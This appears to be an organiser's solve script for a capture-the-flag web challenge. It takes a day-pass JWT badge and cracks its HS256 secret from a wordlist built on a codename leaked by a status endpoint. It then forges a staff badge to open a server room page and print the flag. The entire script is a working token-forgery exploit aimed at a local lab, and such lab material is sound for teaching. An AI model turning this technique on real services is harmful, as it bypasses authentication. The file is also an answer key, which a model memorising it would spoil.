#!/usr/bin/env python3
"""Organiser solve script: python3 solve.py http://127.0.0.1:8004

Shows the full intended path: read the day-pass badge, crack the HS256 secret
against a tiny wordlist (the launch codename leaked by /status), re-sign a staff
badge, and open the server room.
"""
import json
import re
import sys
import urllib.error
import urllib.request

sys.path.insert(0, "app")
import badge  # noqa: E402

base = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://127.0.0.1:8004"
jar = urllib.request.HTTPCookieProcessor()
http = urllib.request.build_opener(jar)


def get(path):
    try:
        reply = http.open(base + path)
    except urllib.error.HTTPError as reply:  # a 403/404 is still a response to read
        return reply.code, reply.read().decode(), reply
    return reply.status, reply.read().decode(), reply


# 1. First visit hands out a day-pass badge as a cookie.
get("/")
cookie = next(c for c in jar.cookiejar if c.name == "badge")
day_token = cookie.value
header, body = badge.readable(day_token)
assert header["alg"] == "HS256" and body["tier"] == "day-pass", "unexpected day-pass badge"

# 2. The server room refuses a day-pass.
status_code, _, _ = get("/server-room")
assert status_code == 403, "day-pass should be refused"

# 3. /status leaks the build codename. Build a tiny wordlist from it, as a cracker would.
_, status_body, _ = get("/status")
codename = json.loads(status_body)["build"]
guesses = {codename, codename.lower(), codename.replace(" ", ""), codename.lower().replace(" ", ""),
           codename.replace(" ", "_").lower(), "letmein", "password", "changeme"}

# 4. Crack HS256: the right secret is the one that verifies the badge we were given.
secret = next((g for g in guesses if badge.verify(day_token, g)), None)
assert secret, "secret not cracked"

# 5. Re-sign our own badge with tier: staff and set it as the cookie.
forged = dict(body, tier="staff", name="Forged Staff")
staff_token = badge.issue(forged, secret)
for c in list(jar.cookiejar):
    jar.cookiejar.clear(c.domain, c.path, c.name)
request = urllib.request.Request(base + "/server-room", headers={"Cookie": f"badge={staff_token}"})
page = http.open(request).read().decode()

flag = re.search(r"NOVA\{[^}]+\}", page)
assert flag, "flag not found"
print("cracked secret:", secret)
print(flag.group())
